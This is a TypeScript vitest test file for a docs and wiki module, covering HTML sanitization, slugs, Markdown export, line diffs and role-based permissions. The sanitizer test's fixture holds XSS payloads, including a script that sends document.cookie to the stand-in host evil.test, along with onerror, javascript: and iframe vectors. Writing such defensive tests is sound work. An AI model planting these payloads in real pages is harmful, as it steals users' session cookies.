import { describe, it, expect } from "vitest";
import {
  sanitizeDocHtml,
  slugifyDocTitle,
  exportDocAsMarkdown,
  computeSimpleLineDiff,
} from "@/domains/docs/entities/DocSanitizer";
import {
  createDocSpaceUseCase,
  createDocPageUseCase,
} from "@/domains/docs/usecases/docUsecases";
import type { IDocRepository } from "@/domains/docs/repository/docRepository";
import { ForbiddenError, ValidationError } from "@/shared/errors/domainErrors";

describe("Phase 6 Docs & Wiki Domain Tests", () => {
  it("strips dangerous XSS vectors (<script>, <iframe>, onerror, javascript: href) while preserving safe HTML", () => {
    const dirty = `
      <h1>Architecture Guide</h1>
      <p>Read <a href="https://example.com/spec">the spec</a> or <a href="javascript:alert(1)">bad link</a>.</p>
      <img src="x" onerror="alert('xss')" />
      <script>fetch('https://evil.test/?c=' + document.cookie)</script>
      <iframe src="https://evil.test/frame"></iframe>
      <ul><li>Safe item</li></ul>
    `;
    const clean = sanitizeDocHtml(dirty);
    expect(clean).toContain("<h1>Architecture Guide</h1>");
    expect(clean).toContain('href="https://example.com/spec"');
    expect(clean).toContain("<li>Safe item</li>");
    expect(clean).not.toContain("<script");
    expect(clean).not.toContain("<iframe");
    expect(clean).not.toContain("onerror");
    expect(clean).not.toContain("javascript:");
  });

  it("slugifies doc titles safely", () => {
    expect(slugifyDocTitle("  API v2: Auth & RLS!  ")).toBe("api-v2-auth-rls");
    expect(slugifyDocTitle("   ")).toMatch(/^doc-\d+$/);
  });

  it("exports doc pages as Markdown with heading", () => {
    const md = exportDocAsMarkdown("Incident Runbook", "## Step 1\nCheck logs.");
    expect(md).toContain("# Incident Runbook");
    expect(md).toContain("## Step 1\nCheck logs.");
  });

  it("computes added and removed lines between versions", () => {
    const diff = computeSimpleLineDiff("line A\nline B", "line A\nline C");
    expect(diff.filter((d) => d.type === "removed").map((d) => d.line)).toEqual(["line B"]);
    expect(diff.filter((d) => d.type === "added").map((d) => d.line)).toEqual(["line C"]);
  });

  it("enforces RBAC: rejects employee creating doc space and rejects guest creating doc page", async () => {
    const stubRepo = {} as IDocRepository;

    await expect(
      createDocSpaceUseCase(
        { orgId: "org-1", userId: "emp-1", role: "employee", email: "emp@example.com" },
        { key: "ENG", name: "Engineering" },
        stubRepo
      )
    ).rejects.toThrow(ForbiddenError);

    await expect(
      createDocSpaceUseCase(
        { orgId: "org-1", userId: "mgr-1", role: "manager", email: "mgr@example.com" },
        { key: "x", name: "Bad Key" },
        stubRepo
      )
    ).rejects.toThrow(ValidationError);

    await expect(
      createDocPageUseCase(
        { orgId: "org-1", userId: "gst-1", role: "guest", email: "gst@example.com" },
        { spaceId: "space-1", title: "Guest Attempt" },
        stubRepo
      )
    ).rejects.toThrow(ForbiddenError);
  });
});
